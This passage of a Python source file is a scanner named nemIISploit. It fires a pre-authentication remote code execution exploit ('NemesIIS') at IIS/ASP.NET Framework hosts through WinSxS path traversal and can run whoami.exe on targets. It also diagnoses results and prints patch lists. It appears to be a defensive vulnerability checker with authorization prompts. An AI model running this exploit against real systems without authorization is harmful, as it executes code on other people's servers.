    return " | ".join(parts) if parts else "(none)"


def print_patches() -> None:
    print(f"{CVE} - Microsoft .NET Framework security updates (2026-12-08)\n")
    print(f"{'KB':<12} {'Fixed build':<34} Affected products")
    print("-" * 100)
    for kb, build, products in PATCHES:
        print(f"{kb:<12} {build:<34} {products[0]}")
        for extra in products[1:]:
            print(f"{'':<12} {'':<34} {extra}")
    print(
        "\nOn the host, verify installed updates (PowerShell):\n"
        "  Get-HotFix | Where-Object { $_.HotFixID -in @("
        + ", ".join(f"'{kb}'" for kb, _, _ in PATCHES)
        + ") }\n"
        "  Get-ItemProperty 'HKLM:\\SOFTWARE\\Microsoft\\NET Framework Setup\\NDP\\v4\\Full' "
        "| Select-Object Release, Version\n"
        "  (Get-Item 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\System.Web.dll')"
        ".VersionInfo.FileVersion\n"
    )


def parse_depths(value: str) -> list[int]:
    depths = []
    for part in value.split(","):
        part = part.strip()
        if not part:
            continue
        try:
            depth = int(part)
        except ValueError as exc:
            raise CheckError(f"invalid depth {part!r}") from exc
        if not 3 <= depth <= 40:
            raise CheckError("depth must be between 3 and 40")
        if depth not in depths:
            depths.append(depth)
    if not depths:
        raise CheckError("no valid depths supplied")
    return depths


def load_paths_file(path: str) -> list[str]:
    values = []
    try:
        with open(path, encoding="utf-8") as fh:
            for line in fh:
                value = line.partition("#")[0].strip()
                if not value:
                    continue
                if not COMPONENT_RE.match(value):
                    raise CheckError(f"invalid WinSxS component at {path}: {value!r}")
                if value not in values:
                    values.append(value)
    except OSError as exc:
        raise CheckError(f"cannot read paths file {path!r}: {exc}") from exc
    if not values:
        raise CheckError(f"paths file {path!r} contains no component names")
    return values


def _prefix_from_path(path: str) -> str:
    """Derive an application prefix from a target URL path.

    ``https://host/app/`` and ``https://host/app`` both give ``app``; a
    trailing filename (``/app/default.aspx``) is dropped so pointing the
    tool at a page inside the application still targets the application.
    """
    segments = [s for s in path.split("/") if s]
    if segments and "." in segments[-1]:
        segments = segments[:-1]
    return "/".join(segments)


def _has_aspnet_indicators(check: dict) -> bool:
    headers = check.get("response_headers") or {}
    return (
        headers.get("x-powered-by", "").lower() == "asp.net"
        or bool(headers.get("x-aspnet-version"))
    )


def response_pattern(checks: list[dict]) -> str:
    """Summarise how a sweep round was answered (drives auto escalation)."""
    valid = [c for c in checks if c.get("status") is not None and not c.get("error")]
    if not valid:
        return "none"
    statuses = {c["status"] for c in valid}
    if statuses == {404}:
        return "not-found"
    if statuses == {400}:
        if all(_has_aspnet_indicators(c) for c in valid):
            return "rejected-aspnet"
        return "rejected-no-aspnet"
    if statuses <= {403, 429}:
        return "blocked"
    if all(500 <= s < 600 for s in statuses):
        return "server-error"
    return "mixed"


def diagnose(res: dict) -> None:
    """Explain a non-vulnerable result from the response evidence.

    Turns uniform response patterns into an explicit diagnosis (and, where
    the evidence shows the request never reached the application, a more
    honest INCONCLUSIVE verdict instead of a false NOT_VULNERABLE).
    """
    if res["result"] == "VULNERABLE":
        return
    checks = [c for c in res["checks"]
              if c.get("status") is not None and not c.get("error")]
    if not checks:
        return
    statuses = [c["status"] for c in checks]
    notes = res["notes"]

    if all(s == 400 for s in statuses):
        if all(_has_aspnet_indicators(c) for c in checks):
            bodies = {c.get("body_snippet", "") for c in checks}
            if bodies == {"Bad Request"}:
                res["diagnosis"] = "patched-signature"
                notes.append(
                    "Every exploit request returned HTTP 400 with ASP.NET "
                    "indicators and an 11-byte 'Bad Request' body - the signature "
                    "of the December 2026 .NET Framework update (KB5139772 / "
                    "hotfix KB5137290), which rejects the request before "
                    "compilation. Consistent with a patched host."
                )
            else:
                res["diagnosis"] = "aspnet-rejected"
                if res["result"] == "NOT_VULNERABLE":
                    res["result"] = "INCONCLUSIVE"
                notes.append(
                    "Every exploit request returned HTTP 400 from ASP.NET, but "
                    "with a different body than the December 2026 CU signature - "
                    "the request was rejected before it could execute (request "
                    "validation or an application-level filter). Verify the patch "
                    "level on the host."
                )
        else:
            res["diagnosis"] = "rejected-before-aspnet"
            if res["result"] == "NOT_VULNERABLE":
                res["result"] = "INCONCLUSIVE"
            servers = sorted({
                (c.get("response_headers") or {}).get("server", "")
                for c in checks if (c.get("response_headers") or {}).get("server")
            })
            notes.append(
                "Every exploit request returned HTTP 400 without ASP.NET "
                "indicators - the request was rejected before it reached the "
                "application (WAF, reverse proxy, API gateway, or IIS-level "
                "filtering). This is not evidence of patching; re-test from a "
                "network position that bypasses the intermediary."
                + (f" Observed Server header(s): {', '.join(servers)}."
                   if servers else "")
            )
    elif all(s == 404 for s in statuses):
        baseline = res.get("baseline") or {}
        if baseline.get("status") == 404:
            res["diagnosis"] = "no-app-at-path"
            notes.append(
                "The baseline request and every exploit probe returned 404 - "
                "nothing responded at the tested path. If the application lives "
                "at a sub-path, point nemi at that URL (the path is used as the "
                "application prefix automatically) or set --prefix."
            )
    elif 400 in statuses and 404 in statuses:
        len_400 = [len(c["request_target"]) for c in checks
                   if c["status"] == 400 and c.get("request_target")]
        len_404 = [len(c["request_target"]) for c in checks
                   if c["status"] == 404 and c.get("request_target")]
        if len_400 and len_404 and max(len_404) < min(len_400):
            res["diagnosis"] = "url-length-limit"
            if res["result"] == "NOT_VULNERABLE":
                res["result"] = "INCONCLUSIVE"
            notes.append(
                f"Requests of up to {max(len_404)} bytes reached the server "
                f"(HTTP 404) while requests of {min(len_400)} bytes and above "
                "were rejected (HTTP 400) - consistent with a URL-length limit "
                "at an intermediary. The scan cannot see the origin past that "
                "limit."
            )


def run_check(target: str, args) -> dict:
    mode = getattr(args, "mode", "marker")
    body_marker = getattr(args, "body_marker", False)
    # Marker-first: every carrier is probed with the exact published marker
    # PoC; the (longer, command-bearing) proof is sent only to a carrier that
    # already returned the marker. A blocked proof command can then never
    # turn a vulnerable host into a false NOT_VULNERABLE.
    marker_probe = mode != "marker" and not getattr(args, "no_marker_probe", False)
    max_component = getattr(args, "max_component", MAX_COMPONENT)

    url = target if "://" in target else "http://" + target
    parts = urlsplit(url)
    if parts.scheme not in ("http", "https"):
        raise CheckError(f"unsupported URL scheme in {target!r}")
    if not parts.hostname:
        raise CheckError(f"could not parse host from {target!r}")

    # Point-and-fire prefix: an explicit --prefix wins; otherwise the target
    # URL's own path is used as the application prefix (site root -> no
    # prefix), so `nemi https://host/app` tests /app automatically.
    explicit_prefix = getattr(args, "prefix", None)
    derived_prefix = _prefix_from_path(parts.path)
    prefix = explicit_prefix if explicit_prefix is not None else derived_prefix
    prefix = prefix.strip("/")
    prefix_conflict = (
        explicit_prefix is not None
        and derived_prefix
        and derived_prefix != prefix
    )

    result = {
        "target": target,
        "tool": NAME,
        "version": VERSION,
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "cve": CVE,
        "mode": mode,
        "marker_probe": marker_probe,
        "body_marker": body_marker,
        "prefix": prefix,
        "paths_mode": "file" if args.paths_file else args.paths,
        "depths": args.depths,
        "auto_depth": bool(getattr(args, "auto_depth", False)),
        "result": "ERROR",
        "aspnet_detected": False,
        "aspnet_version": None,
        "baseline": None,
        "checks": [],
        "execution_context": None,
        "diagnosis": None,
        "truncated": False,
        "notes": [],
    }
    if prefix_conflict:
        result["notes"].append(
            f"--prefix {explicit_prefix!r} overrides the target URL path "
            f"{parts.path!r}."
        )

    marker = args.marker or ("nemi" + secrets.token_hex(4))

    if args.paths_file:
        paths = load_paths_file(args.paths_file)
    elif args.paths == "all":
        paths = list(WINSXS_ALL)
    else:
        paths = list(WINSXS_COMMON)
    for extra in args.winsxs or []:
        if extra not in paths:
            paths.append(extra)

    depths = args.depths
    if args.dry_run:
        for winsxs in paths:
            for depth in depths:
                path = build_path(marker, winsxs, depth, prefix,
                                  "marker" if marker_probe else mode,
                                  max_component, body_marker)
                result["checks"].append({
                    "phase": "probe" if marker_probe else "proof",
                    "mode": "marker" if marker_probe else mode,
                    "winsxs": winsxs,
                    "depth": depth,
                    "request_target": path,
                    "status": None,
                    "marker_found": False,
                })
        if marker_probe and paths:
            result["checks"].append({
                "phase": "proof",
                "mode": mode,
                "winsxs": paths[0],
                "depth": depths[0],
                "request_target": build_path(marker, paths[0], depths[0],
                                             prefix, mode, max_component,
                                             body_marker),
                "status": None,
                "marker_found": False,
                "conditional": True,
            })
        result["result"] = "DRY_RUN"
        return result

    try:
        baseline = baseline_request(url, prefix, args.timeout, args.insecure,
                                    getattr(args, "retries", 0),
                                    getattr(args, "host", None))
        result["baseline"] = {
            "status": baseline["status"],
            "reason": baseline["reason"],
            "headers": sanitize_headers(baseline["headers"]),
            "location": baseline["headers"].get("location"),
            "body_snippet": baseline["body"][:200].decode("utf-8", "replace"),
        }
    except (OSError, http.client.HTTPException, CheckError) as exc:
        result["notes"].append(f"baseline request failed: {exc}")
        if isinstance(exc, ssl.SSLCertVerificationError) or \
                "CERTIFICATE_VERIFY_FAILED" in str(exc):
            result["notes"].append(
                "TLS certificate verification failed (self-signed, expired, or "
                "hostname-mismatched certificate). Re-run with --insecure (or -k) "
                "to skip certificate checks; this does not weaken the check, "
                "which relies on the response marker, not the certificate."
            )
        result["result"] = "ERROR"
        return result

    aspnet, version = detect_aspnet([baseline])
    result["aspnet_detected"] = aspnet
    result["aspnet_version"] = version

    if args.fingerprint_only:
        result["result"] = "FINGERPRINT_ONLY"
        return result

    def send(winsxs: str, depth: int, req_mode: str, phase: str):
        """Send one exploit request, classify it, and record the check."""
        path = build_path(marker, winsxs, depth, prefix, req_mode,
                          max_component, body_marker)
        try:
            resp = http_request(url, path, args.timeout, args.insecure,
                                getattr(args, "retries", 0),
                                getattr(args, "host", None))
        except (OSError, http.client.HTTPException, CheckError) as exc:
            check = {
                "phase": phase,
                "mode": req_mode,
                "winsxs": winsxs,
                "depth": depth,
                "status": None,
                "marker_found": False,
                "error": str(exc),
            }
            result["checks"].append(check)
            result["notes"].append(
                f"{short_winsxs(winsxs)} depth={depth} [{phase}]: "
                f"request failed: {exc}"
            )
            return check, None, None

        payload = get_payload(req_mode)
        marker_header = resp["headers"].get("x-marker")
        body_text = resp["body"].decode("utf-8", "replace") if body_marker else ""
        body_hit = body_marker and payload.body_matches(body_text, marker)
        status, reason, identity = classify(
            resp, marker_header, marker, req_mode, body_marker
        )
        check = {
            "phase": phase,
            "mode": req_mode,
            "winsxs": winsxs,
            "depth": depth,
            "request_target": path,
            "status": resp["status"],
            "reason": resp["reason"],
            "marker_found": payload.matches(marker_header, marker) or body_hit,
            "body_hit": body_hit,
            "marker_header": marker_header,
            "execution_context": identity,
            "classification": status,
            "note": reason,
            "response_headers": sanitize_headers(resp["headers"]),
            "body_snippet": resp["body"][:200].decode("utf-8", "replace"),
        }
        result["checks"].append(check)

        aspnet, version = detect_aspnet([baseline, resp])
        result["aspnet_detected"] = aspnet
        result["aspnet_version"] = version

        if args.delay > 0:
            time.sleep(args.delay)
        return check, status, identity

    attempts = 0
    proof_sent = False
    auto_depth = bool(getattr(args, "auto_depth", False))
    # Round 1 is the configured depth set (auto mode: the published depth 8).
    # If it comes back "not found" or "rejected before ASP.NET", later rounds
    # sweep the escalation ladders - see AUTO_DEPTHS_* above.
    rounds: list[tuple[int, ...]] = [tuple(depths)]
    round_index = 0
    while round_index < len(rounds):
        round_depths = rounds[round_index]
        round_index += 1
        for winsxs in paths:
            for depth in round_depths:
                if attempts >= args.max_requests:
                    result["truncated"] = True
                    result["notes"].append(
                        f"stopped after --max-requests {args.max_requests}; "
                        "re-run with a higher limit or a narrower corpus"
                    )
                    break
                attempts += 1
                req_mode = "marker" if marker_probe else mode
                phase = "probe" if marker_probe else "proof"
                check, status, identity = send(winsxs, depth, req_mode, phase)

                if status == "VULNERABLE":
                    if marker_probe and not proof_sent:
                        # The marker confirms RCE on this carrier; now send the
                        # selected proof to the exact same path/depth.
                        proof_sent = True
                        if attempts < args.max_requests:
                            attempts += 1
                            pcheck, pstatus, pidentity = send(winsxs, depth, mode, "proof")
                            if pstatus == "VULNERABLE":
                                result["execution_context"] = pidentity
                            else:
                                detail = pcheck.get("error") or (
                                    f"HTTP {pcheck.get('status')}"
                                )
                                result["notes"].append(
                                    f"marker probe confirmed code execution at "
                                    f"{short_winsxs(winsxs)} depth={depth}, but the "
                                    f"{get_payload(mode).label} proof returned no "
                                    f"marker ({detail}). The proof command may be "
                                    "blocked by WSH/AppLocker/PowerShell policy; "
                                    "vulnerability is confirmed by the marker alone."
                                )
                        else:
                            result["notes"].append(
                                "marker probe confirmed code execution, but the "
                                "--max-requests budget was exhausted before the "
                                f"{get_payload(mode).label} proof could be sent."
                            )
                        result["result"] = "VULNERABLE"
                    else:
                        result["result"] = "VULNERABLE"
                        if not marker_probe:
                            result["execution_context"] = identity
                    if not args.no_stop:
                        if auto_depth:
                            result["depths"] = list(
                                dict.fromkeys(c["depth"] for c in result["checks"])
                            )
                        return result
                elif status == "INCONCLUSIVE":
                    result["notes"].append(
                        f"{short_winsxs(winsxs)} depth={depth}: {check.get('note')}"
                    )
                    if result["result"] not in ("VULNERABLE", "INCONCLUSIVE"):
                        result["result"] = "INCONCLUSIVE"
            if result["result"] == "VULNERABLE" and not args.no_stop:
                break
            if attempts >= args.max_requests:
                break
        if result["result"] == "VULNERABLE" and not args.no_stop:
            break
        if attempts >= args.max_requests:
            break
        if auto_depth and round_index == 1:
            pattern = response_pattern(result["checks"])
            if pattern == "not-found":
                rounds.append(AUTO_DEPTHS_ESCALATE_404)
            elif pattern == "rejected-no-aspnet":
                rounds.append(AUTO_DEPTHS_ESCALATE_400)
            # blocked / server-error / rejected-aspnet / mixed: escalating
            # cannot help (the requests are being refused, not misrouted), so
            # stop and let diagnose() explain the evidence.

    if auto_depth:
        attempted = list(dict.fromkeys(c["depth"] for c in result["checks"]))
        if attempted:
            result["depths"] = attempted

    if result["result"] == "ERROR":
        classifications = {c.get("classification") for c in result["checks"]}
        if "NOT_VULNERABLE" in classifications:
            result["result"] = "NOT_VULNERABLE"
        elif "INCONCLUSIVE" in classifications:
            result["result"] = "INCONCLUSIVE"
    if result["truncated"] and result["result"] not in ("VULNERABLE",):
        result["result"] = "INCONCLUSIVE"
        if not any("truncated" in note for note in result["notes"]):
            result["notes"].append(
                "enumeration was truncated; the result is inconclusive"
            )
    diagnose(result)
    return result


def human_report(res: dict, verbose: bool = True) -> None:
    print(f"[*] Target: {res['target']}")
    if res.get("prefix"):
        print(f"[*] Application prefix: /{res['prefix']} "
              f"(the target URL path is used automatically; --prefix overrides)")
    baseline = res.get("baseline")
    if baseline:
        print(
            f"[*] Baseline: HTTP {baseline['status']} {baseline['reason']} | "
            f"{fmt_headers(baseline['headers'], ('server', 'x-aspnet-version', 'x-powered-by'))}"
        )
        if baseline.get("location"):
            print(f"[*] Baseline redirect: {baseline['location']}")
    if res["aspnet_detected"]:
        extra = f" (X-AspNet-Version: {res['aspnet_version']})" if res["aspnet_version"] else ""
        print(f"[*] ASP.NET Framework indicators detected{extra}")
    elif baseline:
        print("[!] No ASP.NET Framework indicators in response headers "
              "(headers may be stripped, or this may be ASP.NET Core, which is not affected).")

    payload = get_payload(res.get("mode", "marker"))
    print(f"[*] Payload mode: {payload.label}")
    if res.get("marker_probe"):
        print("[*] Strategy: marker-first - each carrier is probed with the exact "
              "marker PoC; the selected proof is sent only to a carrier that "
              "returned the marker.")
    if res.get("body_marker"):
        print("[*] Body marker: enabled - the marker/proof value is also written to "
              "the response body to survive header-stripping proxies.")
    if res.get("auto_depth"):
        print("[*] Auto-depth: starting at the published depth 8; escalating "
              "through 12,16,20,6,4,3 automatically if no carrier responds "
              "(shortest depths first when a URL-length limit is suspected).")

    if res["result"] == "FINGERPRINT_ONLY":
        print("[*] Fingerprint-only mode: no exploit request was sent.")
    elif res["result"] == "DRY_RUN":
        print(f"[*] Dry run: no network request was sent "
              f"(up to {len(res['checks'])} request(s) would be sent).")
        for check in res["checks"]:
            tag = "proof after a marker hit: " if check.get("conditional") else ""
            print(f"    {tag}depth={check['depth']} {short_winsxs(check['winsxs'])}")
            print(f"    GET {check['request_target']}")
    else:
        print(f"[*] Corpus: {res.get('paths_mode', 'common')} | "
              f"depths: {','.join(map(str, res.get('depths', [DEFAULT_DEPTH])))}")
        for check in res["checks"]:
            if check.get("error"):
                print(f"[-] depth={check['depth']} {short_winsxs(check['winsxs'])}: "
                      f"request error: {check['error']}")
                continue
            if check.get("classification") == "VULNERABLE":
                bullet = "[+]"
            elif check.get("classification") == "INCONCLUSIVE":
                bullet = "[?]"
            else:
                bullet = "[-]"
            phase = f"[{check['phase']}] " if res.get("marker_probe") else ""
            print(f"{bullet} {phase}depth={check['depth']} {short_winsxs(check['winsxs'])}: "
                  f"HTTP {check['status']} {check.get('reason', '')}")
            if verbose and check.get("classification") in ("VULNERABLE", "INCONCLUSIVE"):
                print(f"    {check['note']}")
                if check.get("marker_header"):
                    print(f"    X-Marker: {check['marker_header']}")
                if check.get("execution_context"):
                    print(f"    Execution context: {check['execution_context']}")

    final = res["result"]
    if final == "VULNERABLE":
        print("[+] VULNERABLE - NemesIIS code execution confirmed.")
        if res.get("execution_context"):
            label = payload.identity_label
            print(f"    {label}: {res['execution_context']}")
        else:
            print("    The injected code ran in the ASP.NET worker process and returned the marker.")
        for note in res["notes"]:
            if not note.startswith("--prefix "):
                print(f"    - {note}")
        print("    Apply the December 2026 .NET Framework security update immediately.")
        print("    See: nemi --show-patches")
    elif final == "NOT_VULNERABLE":
        attempts = len([c for c in res["checks"] if c.get("status") is not None])
        print(f"[-] NOT VULNERABLE - no evidence of exploitation after "
              f"{attempts} attempt(s).")
        if res.get("diagnosis"):
            print(f"[*] Diagnosis: {DIAGNOSIS_TEXT.get(res['diagnosis'], res['diagnosis'])}")
        else:
            print("    Confirm patch level on the host; a WAF or path/depth mismatch can mask "
                  "a vulnerable system.")
        for note in res["notes"]:
            if not note.startswith("--prefix "):
                print(f"    - {note}")
    elif final == "INCONCLUSIVE":
        print("[?] INCONCLUSIVE - the check could not determine vulnerability.")
        if res.get("diagnosis"):
            print(f"[*] Diagnosis: {DIAGNOSIS_TEXT.get(res['diagnosis'], res['diagnosis'])}")
        for note in res["notes"]:
            if not note.startswith("--prefix "):
                print(f"    - {note}")
    elif final == "ERROR":
        print("[!] ERROR - the check could not be completed.")
        for note in res["notes"]:
            print(f"    - {note}")

    for note in res["notes"]:
        if note.startswith("--prefix "):
            print(f"[!] {note}")


def parse_args(argv=None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        prog=TOOL,
        description=(
            f"nemIISploit (command: nemi) - remote checker for NemesIIS "
            f"({CVE}), the pre-authentication RCE in IIS + ASP.NET Framework. "
            "Sends the published PoC and looks for the X-Marker response header."
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Examples:\n"
            "  %(prog)s --fingerprint-only https://iis.example.com\n"
            "  %(prog)s https://iis.example.com\n"
            "  %(prog)s --exec-proof https://iis.example.com\n"
            "  %(prog)s --whoami https://iis.example.com\n"
            "  %(prog)s --proof hostname https://iis.example.com\n"
            "  %(prog)s --paths all --thorough https://iis.example.com\n"
            "  %(prog)s --paranoid --body-marker https://iis.example.com\n"
            "  %(prog)s --targets-file targets.txt --json\n"
            "  %(prog)s --show-patches\n"
        ),
    )
    parser.add_argument("targets", nargs="*", help="target URL(s), e.g. https://host:port")
    parser.add_argument("--targets-file", "-f", help="file with one target per line")
    parser.add_argument("--prefix", default=None,
                        help="application path prefix (e.g. 'app' for /app); default: "
                             "derived from the target URL's own path")
    parser.add_argument("--marker", help="12-character marker value (default: random)")
    parser.add_argument("--proof", choices=PROOF_CHOICES,
                        help="payload/proof mode (default: marker); "
                             "--exec-proof/--whoami are aliases")
    parser.add_argument("--exec-proof", action="store_true",
                        help="use the fixed whoami-equivalent execution-context proof "
                             "(read-only; no arbitrary commands)")
    parser.add_argument("--whoami", action="store_true",
                        help="execute the literal command whoami.exe on the target and "
                             "return its output in X-Marker (fixed command; no "
                             "arbitrary commands)")
    parser.add_argument("--paths", choices=("common", "all"), default="common",
                        help="WinSxS corpus: common (30 paths, default) or all (51 paths)")
    parser.add_argument("--paths-file", help="load a custom WinSxS component list")
    parser.add_argument("--winsxs", action="append",
                        help="additional WinSxS component path to try (repeatable)")
    parser.add_argument("--depths", default=None,
                        help="comma-separated traversal depths (default: automatic - "
                             "depth 8 first, then 12,16,20,6,4,3 when nothing responds; "
                             "e.g. 8,12,16 to force a fixed set)")
    parser.add_argument("--thorough", action="store_true",
                        help="shorthand for --paths all --depths 8,12,16")
    parser.add_argument("--paranoid", action="store_true",
                        help="maximum-coverage preset: --paths all --depths 8,12,16,20")
    parser.add_argument("--max-requests", type=int, default=500,
                        help="safety cap on exploit attempts per target (default: 500)")
    parser.add_argument("--max-component", type=int, default=MAX_COMPONENT,
                        help="decoded VB payload ceiling (default: 254). The "
                             "payload is used as an #ExternalSource filename, so "
                             "longer payloads fail to compile on the target")
    parser.add_argument("--delay", type=float, default=0.0,
                        help="seconds to sleep between attempts (default: 0)")
    parser.add_argument("--no-stop", action="store_true",
                        help="continue enumerating after the first vulnerable result")
    parser.add_argument("--no-marker-probe", action="store_true",
                        help="send the selected proof payload directly instead of "
                             "probing each carrier with the marker PoC first "
                             "(default: marker-first for all non-marker modes)")
    parser.add_argument("--body-marker", action="store_true",
                        help="also write the marker/proof value into the response "
                             "body, surviving proxies that strip the X-Marker header")
    parser.add_argument("--retries", type=int, default=2,
                        help="retries per request on connection errors (default: 2; "
                             "0 disables)")
    parser.add_argument("--host",
                        help="override the Host header (for virtual-host routing "
                             "behind a reverse proxy or CDN; TLS SNI is unaffected)")
    parser.add_argument("--timeout", type=float, default=20.0,
                        help="per-request timeout (default: 20s)")
    parser.add_argument("--insecure", "-k", action="store_true",
                        help="disable TLS certificate verification (curl-style -k)")
    parser.add_argument("--fingerprint-only", action="store_true",
                        help="only fingerprint the target; do not send the exploit")
    parser.add_argument("--dry-run", action="store_true",
                        help="print the request(s) that would be sent; do not connect")
    parser.add_argument("--json", action="store_true",
                        help="emit JSON instead of human-readable output")
    parser.add_argument("--yes", "-y", action="store_true",
                        help="skip the authorization confirmation prompt")
    parser.add_argument("--show-patches", action="store_true",
                        help="print the patch matrix and exit")
    parser.add_argument("--version", action="version", version=f"{TOOL} {VERSION}")
    return parser.parse_args(argv)


def resolve_mode(args) -> str:
    """Map --proof and the shorthand flags to a payload registry key."""
    requested = []
    proof = getattr(args, "proof", None)
    if proof:
        requested.append("exec-proof" if proof == "identity" else proof)
    for mode, attr in (
        ("exec-proof", "exec_proof"),
        ("whoami", "whoami"),
    ):
        if getattr(args, attr, False):
            requested.append(mode)
    unique = list(dict.fromkeys(requested))
    if len(unique) > 1:
        raise CheckError(
            "select only one proof mode "
            "(--proof/--exec-proof/--whoami)"
        )
    return unique[0] if unique else "marker"


def confirm(args) -> bool:
    if args.fingerprint_only or args.dry_run or args.show_patches:
        return True
    if args.yes:
        return True
    if not sys.stdin.isatty():
        print(
            "[!] Refusing to send the exploit request without confirmation. "
            "Re-run with --yes if you are authorized.",
            file=sys.stderr,
        )
        return False
    payload = get_payload(getattr(args, "mode", "marker"))
    if payload.command is not None:
        proof = payload.proof or payload.command
        payload_text = (
            f"    The payload runs the fixed, read-only proof {proof} and returns\n"
            "    its output in a response header; it does not accept arbitrary\n"
            "    commands, write files, or persist.\n"
        )
    elif payload.identity_output:
        payload_text = (
            "    The payload sets a response header containing the worker-process\n"
            "    identity; it does not run commands, write files, or persist.\n"
        )
    else:
        payload_text = (
            "    The payload only sets a response header and ends the response; it does\n"
            "    not write files, run commands, or persist.\n"
        )
    if getattr(args, "body_marker", False):
        payload_text += (
            "    With --body-marker the same value is also written into the response\n"
            "    body, so it may appear in proxy logs and caches.\n"
        )
    print(
        "\n[!] WARNING: This check sends the NemesIIS exploit request to the target.\n"
        "    It executes attacker-controlled code in the ASP.NET worker process.\n"
        + payload_text
        + "    Only run this against systems you are explicitly authorized to test.\n",
        file=sys.stderr,
    )
    try:
        answer = input("Continue? [y/N] ").strip().lower()
    except EOFError:
        return False
    return answer in ("y", "yes")


def main(argv=None) -> int:
    args = parse_args(argv)

    if args.show_patches:
        print_patches()
        return 0

    try:
        args.mode = resolve_mode(args)
    except CheckError as exc:
        print(f"[!] {exc}", file=sys.stderr)
        return 1

    if args.marker is not None and not MARKER_RE.match(args.marker):
        print(f"[!] --marker must be exactly 12 characters of [A-Za-z0-9_-]; "
              f"got {args.marker!r}", file=sys.stderr)
        return 1

    if not 1 <= args.max_component <= 2000:
        print("[!] --max-component must be between 1 and 2000", file=sys.stderr)
        return 1
    if not args.fingerprint_only:
        try:
            get_payload(args.mode).component("nemiTEST1234", args.max_component,
                                             body_marker=args.body_marker)
        except CheckError as exc:
            print(f"[!] {exc}", file=sys.stderr)
            return 1

    try:
        if args.paranoid:
            args.paths = "all"
            args.depths = parse_depths("8,12,16,20")
            args.auto_depth = False
        elif args.thorough:
            args.paths = "all"
            args.depths = parse_depths("8,12,16")
            args.auto_depth = False
        elif args.depths is not None:
            args.depths = parse_depths(args.depths)
            args.auto_depth = False
        else:
            args.depths = [DEFAULT_DEPTH]
            args.auto_depth = True
    except CheckError as exc:
        print(f"[!] {exc}", file=sys.stderr)
        return 1

    if args.max_requests < 1:
        print("[!] --max-requests must be positive", file=sys.stderr)
        return 1

    if not 0 <= args.retries <= 10:
        print("[!] --retries must be between 0 and 10", file=sys.stderr)
        return 1

    targets: list[str] = list(args.targets)
    if args.targets_file:
        try:
            with open(args.targets_file, encoding="utf-8") as fh:
                for line in fh:
                    line = line.strip()
                    if line and not line.startswith("#"):
                        targets.append(line)
        except OSError as exc:
            print(f"[!] could not read targets file: {exc}", file=sys.stderr)
            return 1

    targets = [t for t in targets if t]
    if not targets:
        print("[!] no targets specified (use a positional target or --targets-file)",
              file=sys.stderr)
        return 1

    if not confirm(args):
        return 1

    results = []
    for target in targets:
        try:
            res = run_check(target, args)
        except CheckError as exc:
            res = {
                "target": target,
                "tool": NAME,
                "version": VERSION,
                "timestamp": datetime.now(timezone.utc).isoformat(),
                "cve": CVE,
                "mode": getattr(args, "mode", "marker"),
                "marker_probe": (
                    getattr(args, "mode", "marker") != "marker"
                    and not getattr(args, "no_marker_probe", False)
                ),
                "body_marker": getattr(args, "body_marker", False),
                "paths_mode": "file" if args.paths_file else args.paths,
                "depths": args.depths,
                "auto_depth": getattr(args, "auto_depth", False),
                "result": "ERROR",
                "notes": [str(exc)],
                "checks": [],
                "aspnet_detected": False,
                "execution_context": None,
                "diagnosis": None,
                "truncated": False,
                "baseline": None,
            }
        results.append(res)
        if not args.json:
            print()
            human_report(res, verbose=True)

    vulnerable = sum(1 for r in results if r["result"] == "VULNERABLE")
    inconclusive = sum(1 for r in results if r["result"] in ("INCONCLUSIVE", "ERROR"))

    if args.json:
        print(json.dumps(results, indent=2))
    else:
        print()
        print(f"Summary: {len(results)} target(s) | {vulnerable} vulnerable | "
              f"{inconclusive} inconclusive/error")

    if vulnerable:
        return 3
    if inconclusive:
        return 2
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\n[!] interrupted", file=sys.stderr)
        sys.exit(130)
